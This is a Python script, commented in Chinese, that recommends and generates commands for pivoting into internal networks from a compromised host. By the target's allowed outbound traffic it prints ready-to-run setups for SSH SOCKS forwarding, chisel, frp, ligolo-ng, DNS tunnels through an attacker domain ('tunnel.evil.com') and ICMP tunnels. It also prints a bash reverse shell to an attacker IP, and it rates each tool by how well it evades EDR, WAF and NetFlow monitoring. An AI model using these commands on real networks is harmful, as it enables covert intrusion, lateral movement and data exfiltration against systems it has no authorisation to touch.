#!/usr/bin/env python3
"""
内网隧道选型与命令生成器（tunnel_plan.py）
=========================================
internal-tunnel 卡的强制步骤 3/4 就是本脚本。纯 stdlib，无依赖。

  python3 tunnel_plan.py recommend --have shell --egress http
  python3 tunnel_plan.py emit --kind chisel --attacker 1.2.3.4 --case mycase
  python3 tunnel_plan.py check                 # 本机有哪些隧道工具
  python3 tunnel_plan.py emit --list           # 列出全部 kind

判据是「目标能出什么协议」而不是「我们会什么工具」：
出站 22 → ssh；出站 80/443 → chisel/frp(http)；出站任意 → ligolo(tun)；
只出 ICMP → psu（见 references/psu-icmp-tunnel.md）；完全不出站 → 只能反向连入。
"""
import argparse, os, platform, shutil, sys

KINDS = {
    "ssh-d": {
        "name": "SSH 动态转发（有 ssh 凭据 + 目标能出 22）",
        "egress": ["22"],
        "need": ["ssh"],
        "pros": "零落地文件、最不容易被 EDR 抓、支持 SOCKS5",
        "cons": "需要 ssh 凭据；22 出站常被限制；流量是 ssh 特征",
    },
    "ssh-r": {
        "name": "SSH 反向转发（目标无公网 / 出站 22）",
        "egress": ["22"],
        "need": ["ssh"],
        "pros": "目标主动连出，攻击机不需要可达目标",
        "cons": "攻击机要跑 sshd 且 GatewayPorts 视配置；账号要能登录",
    },
    "chisel": {
        "name": "chisel（出站 80/443，单文件）",
        "egress": ["80", "443"],
        "need": ["chisel"],
        "pros": "单二进制、HTTP 隧道、R:socks 一行拿 SOCKS5、WAF 下像普通 HTTP",
        "cons": "默认明文（配 --tls 或走 https 反代）；长连接心跳特征",
    },
    "frp": {
        "name": "frp（出站 80/443，长期稳定 + 多服务）",
        "egress": ["80", "443", "7000"],
        "need": ["frpc"],
        "pros": "配置化、支持 socks5 插件、断线重连、多端口映射",
        "cons": "两个二进制 + 两个 ini 文件落地，文件数比 chisel 多",
    },
    "ligolo": {
        "name": "ligolo-ng（要 tun 网卡 / 全协议 / 多网段）",
        "egress": ["11601", "443"],
        "need": ["ligolo-proxy", "ligolo-agent"],
        "pros": "真 tun 网卡，nmap/内网扫描不用 socks，多网段直接路由；TLS 加密",
        "cons": "攻击机要 root 建 tun；agent 落地文件；需要 ip route 加段",
    },
    "dns": {
        "name": "DNS 隧道（只放 53 / 出站几乎全封）",
        "egress": ["53"],
        "need": ["iodine", "dnscat2"],
        "pros": "53 通常放行；查询混在正常解析里，NetFlow 上就是 DNS",
        "cons": "要自有域名 + NS 委派；带宽 KB/s 级；iodine 特征明显，dnscat2 更隐蔽",
    },
    "icmp": {
        "name": "ICMP 隧道（只放 ICMP 出站）",
        "egress": ["icmp"],
        "need": [],
        "pros": "只放 ICMP 的环境唯一出路",
        "cons": "无重传/无拥塞控制、单包 ~1400B、需要 CAP_NET_RAW；协议见 references/psu-icmp-tunnel.md",
    },
    "revshell": {
        "name": "反向 shell（目标连不进来 / 无隧道价值）",
        "egress": ["any"],
        "need": [],
        "pros": "最快拿到交互",
        "cons": "不是隧道、不持久、断线即失；只适合先落地再建隧道",
    },
}

def detect():
    """本机已装哪些工具"""
    names = {"ssh": "ssh", "chisel": "chisel", "frpc": "frpc", "ligolo-proxy": "proxy",
             "ligolo-agent": "agent", "proxychains": "proxychains4"}
    found = {}
    for key, binname in names.items():
        p = shutil.which(binname)
        found[key] = p
    return found

def recommend(have, egress, os_name=None):
    ALIAS = {"http": ["80", "443"], "https": ["443"], "web": ["80", "443"],
             "ssh": ["22"], "dns": ["53"], "icmp": ["icmp"], "any": None, "all": None}
    raw = [e.strip().lower() for e in egress.split(",")] if egress else []
    eg, wildcard = set(), False
    for e in raw:
        if e in ("any", "all"):
            wildcard = True
        elif e in ALIAS and ALIAS[e]:
            eg.update(ALIAS[e])
        else:
            eg.add(e)
    def ok(k):
        need = KINDS[k]["egress"]
        if wildcard:
            return True
        if "icmp" in need:
            return "icmp" in eg
        return any(e in need for e in eg)
    cands = [k for k in KINDS if k != "revshell" and ok(k)]
    order = ["ssh-d", "chisel", "ligolo", "frp", "ssh-r", "dns", "icmp"]
    cands.sort(key=lambda k: order.index(k) if k in order else 99)
    if have == "shell" and not cands:
        cands = ["revshell"]
    return cands

def emit(kind, attacker, case, lport=1080, rport=8080):
    d = f"exports/bot-recovery/{case}/测绘/tunnel" if case else "exports/tunnel"
    L = []
    if kind == "ssh-d":
        L += ["# 攻击机（需要目标 ssh 凭据）",
              f"ssh -D {lport} -N -f user@TARGET_IP",
              f"# 验证：curl -x socks5h://127.0.0.1:{lport} http://10.0.0.1/",
              f"# 证据落盘：mkdir -p {d} && ssh -D {lport} -N -v user@TARGET_IP 2> {d}/ssh.log"]
    elif kind == "ssh-r":
        L += ["# 目标侧主动连出（攻击机需 sshd 且允许转发）",
              f"ssh -R {lport} -N -f user@{attacker}",
              "# 攻击机 sshd 需 GatewayPorts yes（否则只绑 127.0.0.1）",
              f"curl -x socks5h://127.0.0.1:{lport} http://10.0.0.1/"]
    elif kind == "chisel":
        L += ["# 攻击机", f"chisel server --reverse --socks5 -p {rport} --tls-domain {attacker}",
              "# 目标", f"./chisel client https://{attacker}:{rport} R:socks",
              f"# 验证（socks 在攻击机 127.0.0.1:{lport}）",
              f"curl -x socks5h://127.0.0.1:{lport} http://10.0.0.1/",
              f"# 证据：server 日志 tee {d}/chisel-server.log"]
    elif kind == "frp":
        L += ["# 攻击机 frps.ini",
              f"[common]\nbind_port = {rport}\ntoken = CHANGE_ME",
              "# 目标 frpc.ini",
              f"[common]\nserver_addr = {attacker}\nserver_port = {rport}\ntoken = CHANGE_ME",
              f"[socks5]\ntype = tcp\nremote_port = {lport}\nplugin = socks5",
              f"# 攻击机: ./frps -c frps.ini ；目标: ./frpc -c frpc.ini",
              f"curl -x socks5h://127.0.0.1:{lport} http://10.0.0.1/"]
    elif kind == "ligolo":
        L += ["# 攻击机", "sudo ./proxy -selfcert -laddr 0.0.0.0:11601",
              "# 目标", f"./agent -connect {attacker}:11601 -ignore-cert",
              "# ligolo 控制台", "session\nifconfig\nstart",
              "# 攻击机加路由（内网段按 ifconfig 结果替换）",
              "sudo ip route add 10.0.0.0/24 dev ligolo",
              "# 直接用内网 IP，不需要 socks：nmap -sT 10.0.0.5"]
    elif kind == "dns":
        L += ["# 攻击机（自有域名 tunnel.evil.com 的 NS 委派到本机）",
              "sudo iodined -f -c -P PASS 10.0.0.1 tunnel.evil.com",
              "# 目标",
              "sudo iodine -f -P PASS tunnel.evil.com",
              "# 备选 dnscat2（更隐蔽，走 TXT/CNAME）",
              "#   攻击机: ruby dnscat2-server.rb tunnel.evil.com",
              "#   目标:   ./dnscat2 tunnel.evil.com",
              "# 验证：攻击机 ping 10.0.0.2 / ssh 10.0.0.2"]
    elif kind == "icmp":
        L += ["# 见 references/psu-icmp-tunnel.md（HEADER !HB, AES-128-CBC）",
              "# 攻击机（需 CAP_NET_RAW）", "sudo python3 PSU.py -s 0.0.0.0 -p 1080",
              "# 目标", f"sudo python3 PSU.py -c {attacker} -p 1080",
              f"# 然后 socks5 到攻击机 127.0.0.1:1080"]
    elif kind == "revshell":
        L += [f"bash -i >& /dev/tcp/{attacker}/4444 0>&1",
              f"# 攻击机: nc -lvnp 4444",
              "# 拿到后立刻升级：python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"]
    else:
        L = [f"unknown kind: {kind}"]
    return "\n".join(L)

def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)
    r = sub.add_parser("recommend")
    r.add_argument("--have", default="shell")
    r.add_argument("--egress", default="http")
    e = sub.add_parser("emit")
    e.add_argument("--kind")
    e.add_argument("--attacker", required=True)
    e.add_argument("--case", default="")
    e.add_argument("--lport", type=int, default=1080)
    e.add_argument("--rport", type=int, default=8080)
    e.add_argument("--list", action="store_true")
    sub.add_parser("check")
    a = ap.parse_args()

    if a.cmd == "check":
        f = detect()
        for k, v in f.items():
            print(f"  {k:14s} {'OK  ' + v if v else 'MISSING'}")
        print(f"  os: {platform.system()} {platform.release()}")
        return
    if a.cmd == "recommend":
        cands = recommend(a.have, a.egress)
        print(f"have={a.have} egress={a.egress} →")
        for k in cands:
            print(f"  [{k}] {KINDS[k]['name']}")
            print(f"      优点: {KINDS[k]['pros']}")
            print(f"      代价: {KINDS[k]['cons']}")
        if cands:
            print(f"\n首选: {cands[0]}  →  python3 tunnel_plan.py emit --kind {cands[0]} --attacker <IP> --case <案卷>")
        return
    if a.cmd == "emit":
        if a.list or not a.kind:
            for k, v in KINDS.items():
                print(f"  {k:10s} {v['name']}")
            return
        print(emit(a.kind, a.attacker, a.case, a.lport, a.rport))

if __name__ == "__main__":
    main()
